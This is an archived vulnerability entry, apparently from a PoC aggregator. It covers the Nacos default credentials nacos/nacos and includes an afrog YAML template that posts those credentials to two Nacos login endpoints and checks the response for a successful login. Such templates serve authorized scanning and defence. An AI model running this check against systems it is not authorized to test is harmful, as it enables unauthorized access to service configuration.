---
title: 'nacos-default-password: Nacos Default Password'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Nacos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-default-password.yaml
biupoc_url: https://poc.biu.life/ti/PPFxT9bb_T09lMRwTf5PU637ykMPBY5_8oYhzqXCDGtQgnXYj7Ou4qewerOpf9ZgvPQ12TueGJERiw
references:
- https://github.com/alibaba/nacos/issues/11957
- https://nacos.io/en/docs/guide/admin/console-guide/
- https://nacos.io/en/docs/guide/user/auth
- https://nacos.io/en-us/docs/auth.html
- https://developer.aliyun.com/ask/523343
- https://github.com/projectdiscovery/nuclei-templates/issues/7962
- https://nacos.io/en-us/docs/console-guide.html
- https://www.hxstrive.com/subject/spring_cloud_alibaba_nacos/2512.htm
- https://developer.aliyun.com/ask/679562
- https://github.com/emadshanab/goby_poc5/blob/main/Alibaba_Nacos_Default_password.json
---

# nacos-default-password: Nacos Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PPFxT9bb_T09lMRwTf5PU637ykMPBY5_8oYhzqXCDGtQgnXYj7Ou4qewerOpf9ZgvPQ12TueGJERiw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nacos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nacos 默认账号密码为nacos/nacos

## PoC

```yaml
id: nacos-default-password

info:
  name: Nacos Default Password
  author: zan8in
  severity: high
  verified: true
  description: |-
    Nacos 默认账号密码为nacos/nacos
  tags: nacos,default-password
  created: 2025/03/27

rules:
  r0:
    request:
      method: POST
      path: /v1/auth/users/login
      body: username=nacos&password=nacos
    expression: response.status == 200 && response.body.bcontains(b'"username":')  && response.body.bcontains(b'"nacos"')
  r1:
    request:
      method: POST
      path: /nacos/v1/auth/users/login
      body: username=nacos&password=nacos
    expression: response.status == 200 && response.body.bcontains(b'"username":')  && response.body.bcontains(b'"nacos"')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_nacos-default-password-nacos-default-password.yaml`](../../pocs/2025/2025_nacos-default-password-nacos-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-default-password.yaml
- https://github.com/alibaba/nacos/issues/11957
- https://nacos.io/en/docs/guide/admin/console-guide/
- https://nacos.io/en/docs/guide/user/auth
- https://nacos.io/en-us/docs/auth.html
- https://developer.aliyun.com/ask/523343
- https://github.com/projectdiscovery/nuclei-templates/issues/7962
- https://nacos.io/en-us/docs/console-guide.html
- https://www.hxstrive.com/subject/spring_cloud_alibaba_nacos/2512.htm
- https://developer.aliyun.com/ask/679562
- https://github.com/emadshanab/goby_poc5/blob/main/Alibaba_Nacos_Default_password.json
